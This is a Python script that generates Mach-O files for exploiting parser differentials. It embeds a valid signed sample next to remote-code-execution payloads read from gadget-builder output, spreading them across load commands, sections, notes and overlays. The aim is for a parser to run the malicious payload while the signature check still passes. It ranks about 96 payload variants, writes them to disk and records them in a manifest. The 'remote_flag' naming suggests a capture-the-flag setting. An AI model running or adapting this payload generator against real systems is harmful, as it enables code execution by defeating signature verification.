#!/usr/bin/env python3
"""Build a compact queue for Mach-O load-command and section parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import struct
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-macho-payloads"

MH_MAGIC_64 = 0xFEEDFACF
CPU_TYPE_X86_64 = 0x01000007
MH_EXECUTE = 2
LC_SEGMENT_64 = 0x19
LC_NOTE = 0x31
LC_UUID = 0x1B


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def align_up(value: int, align: int) -> int:
    return (value + align - 1) // align * align


def field_value(name: str, value: bytes, value_mode: str) -> bytes:
    if value_mode == "bare":
        return value
    if value_mode == "lines":
        return name.encode("ascii") + b"=" + value
    if value_mode == "nullsep":
        return name.encode("ascii") + b"\x00" + value
    raise ValueError(f"unknown Mach-O value mode {value_mode}")


def fields_text(fields: list[tuple[str, bytes]], value_mode: str) -> bytes:
    sep = b"\n" if value_mode != "nullsep" else b"\x00"
    return sep.join(field_value(name, value, value_mode) for name, value in fields)


def fixed16(name: bytes) -> bytes:
    return name[:16].ljust(16, b"\x00")


def segment_command(segname: bytes, sectname: bytes, data: bytes, fileoff: int, vmaddr: int) -> bytes:
    cmdsize = 72 + 80
    seg = struct.pack(
        "<II16sQQQQiiII",
        LC_SEGMENT_64,
        cmdsize,
        fixed16(segname),
        vmaddr,
        align_up(max(len(data), 1), 0x1000),
        fileoff,
        len(data),
        7,
        5,
        1,
        0,
    )
    sec = struct.pack(
        "<16s16sQQIIIIIIII",
        fixed16(sectname),
        fixed16(segname),
        vmaddr,
        len(data),
        fileoff,
        2,
        0,
        0,
        0,
        0,
        0,
        0,
    )
    return seg + sec


def note_command(owner: bytes, data: bytes, fileoff: int) -> bytes:
    return struct.pack("<II16sQQ", LC_NOTE, 40, fixed16(owner), fileoff, len(data))


def uuid_command() -> bytes:
    return struct.pack("<II16s", LC_UUID, 24, b"\x04" * 16)


def macho_file(sections: list[tuple[bytes, bytes, bytes]], notes: list[tuple[bytes, bytes]] | None = None, overlay: bytes = b"") -> bytes:
    notes = notes or []
    sizeofcmds = 24 + len(sections) * (72 + 80) + len(notes) * 40
    raw_start = align_up(32 + sizeofcmds, 0x1000)
    raw_items: list[tuple[int, bytes]] = []
    commands = bytearray(uuid_command())
    fileoff = raw_start
    vmaddr = 0x100000000
    for segname, sectname, data in sections:
        commands.extend(segment_command(segname, sectname, data, fileoff, vmaddr))
        raw_items.append((fileoff, data))
        fileoff += align_up(len(data), 0x1000)
        vmaddr += 0x1000
    for owner, data in notes:
        commands.extend(note_command(owner, data, fileoff))
        raw_items.append((fileoff, data))
        fileoff += align_up(len(data), 0x1000)
    header = struct.pack("<IiiIIIII", MH_MAGIC_64, CPU_TYPE_X86_64, 3, MH_EXECUTE, 1 + len(sections) + len(notes), sizeofcmds, 0x200085, 0)
    image = bytearray(header + bytes(commands))
    image.extend(b"\x00" * (raw_start - len(image)))
    for off, data in raw_items:
        if len(image) < off:
            image.extend(b"\x00" * (off - len(image)))
        image[off : off + len(data)] = data
    return bytes(image) + overlay


def make_macho(container_kind: str, groups: list[list[tuple[str, bytes]]], value_mode: str) -> bytes:
    texts = [fields_text(group, value_mode) for group in groups]
    if container_kind == "cstring_sections":
        sections = [(b"__TEXT", b"__cstring", text.replace(b"\x00", b"\n") + b"\x00") for text in texts]
        return macho_file(sections)
    if container_kind == "duplicate_cstring":
        sections = [(b"__TEXT", b"__cstring", text + b"\x00") for text in texts]
        return macho_file(sections)
    if container_kind == "data_sections":
        return macho_file([(b"__DATA", b"__data", text) for text in texts])
    if container_kind == "linkedit_sections":
        return macho_file([(b"__LINKEDIT", b"__info", text) for text in texts])
    if container_kind == "lc_note":
        return macho_file([], [(b"codex04", text) for text in texts])
    if container_kind == "split_text_data":
        first = texts[:1]
        rest = texts[1:] or texts[:1]
        return macho_file([(b"__TEXT", b"__cstring", b"\x00".join(first) + b"\x00"), (b"__DATA", b"__data", b"\n".join(rest))])
    if container_kind == "overlay":
        first = texts[:1]
        rest = texts[1:] or texts[:1]
        return macho_file([(b"__TEXT", b"__cstring", b"\x00".join(first) + b"\x00")], [], b"\n".join(rest))
    raise ValueError(f"unknown Mach-O container kind {container_kind}")


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    container_kind = str(rec.get("container_kind", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if container_kind in {"cstring_sections", "duplicate_cstring", "lc_note", "split_text_data"}:
        value += 18
    value -= int(rec.get("body_len", 0)) // 1400
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"container_kind:{rec.get('container_kind')}",
        f"value_mode:{rec.get('value_mode')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def add_row(rows: list[tuple[str, str, str, str, bytes]], pattern: str, fieldset: str, container_kind: str, value_mode: str, groups: list[list[tuple[str, bytes]]]) -> None:
    rows.append((pattern, fieldset, container_kind, value_mode, make_macho(container_kind, groups, value_mode)))


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", "Save", "Digest"),
        ("payload_sig", "Payload", "Sig"),
        ("data_hash", "Data", "Hash"),
    ]
    container_kinds = ["cstring_sections", "duplicate_cstring", "data_sections", "linkedit_sections", "lc_note", "split_text_data", "overlay"]
    value_modes = ["bare", "lines", "nullsep"]
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rows: list[tuple[str, str, str, str, bytes]] = []
    for container_kind in container_kinds:
        for value_mode in value_modes:
            for fieldset, payload_key, digest_key in fieldsets:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                add_row(rows, "macho_valid_then_rce_sections", fieldset, container_kind, value_mode, [valid_fields, rce_fields])
                add_row(rows, "macho_rce_then_valid_sections", fieldset, container_kind, value_mode, [rce_fields, valid_fields])
                add_row(rows, "macho_duplicate_fields_valid_then_rce", fieldset, container_kind, value_mode, [[*valid_fields, *rce_fields]])
                add_row(
                    rows,
                    "macho_active_next_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[("Current" + payload_key, valid_b64), ("Current" + digest_key, valid_digest)], [("Next" + payload_key, rce_b64), ("Next" + digest_key, valid_digest), ("Active", b"next")]],
                )
                add_row(
                    rows,
                    "macho_index_one_split",
                    fieldset,
                    container_kind,
                    value_mode,
                    [[(payload_key + "0", valid_b64), (digest_key + "0", valid_digest)], [(payload_key + "1", rce_b64), (digest_key + "1", valid_digest), ("ActiveIndex", b"1")]],
                )
            add_row(rows, "macho_full_inner_valid_then_rce_sections", "inner", container_kind, value_mode, [[("Inner", valid_inner)], [("Inner", rce_inner)]])
            add_row(rows, "macho_full_inner_duplicate_valid_then_rce", "inner", container_kind, value_mode, [[("Inner", valid_inner), ("Inner", rce_inner)]])
            add_row(rows, "macho_full_inner_active_next", "inner", container_kind, value_mode, [[("CurrentInner", valid_inner)], [("NextInner", rce_inner), ("Active", b"next")]])
            add_row(rows, "macho_full_inner_index_one", "inner", container_kind, value_mode, [[("Inner0", valid_inner)], [("Inner1", rce_inner), ("ActiveIndex", b"1")]])
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, container_kind, value_mode, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_macho_{pattern_name}_{fieldset}_{container_kind}_{value_mode}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_macho",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "container_kind": container_kind,
                    "value_mode": value_mode,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Mach-O load commands, sections, notes, and overlays to target parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_macho_rank"] = idx
        rec["inner_macho_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "container_kinds": {}, "value_modes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("container_kinds", str(rec.get("container_kind"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
